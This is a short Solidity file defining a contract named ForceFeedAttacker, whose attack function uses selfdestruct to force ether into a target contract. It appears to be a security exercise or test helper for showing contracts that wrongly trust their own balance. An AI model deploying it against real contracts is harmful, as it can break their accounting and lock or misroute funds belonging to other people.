
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

contract ForceFeedAttacker {
    constructor() payable {}

    function attack(address payable target) external {
        selfdestruct(target);
    }
}
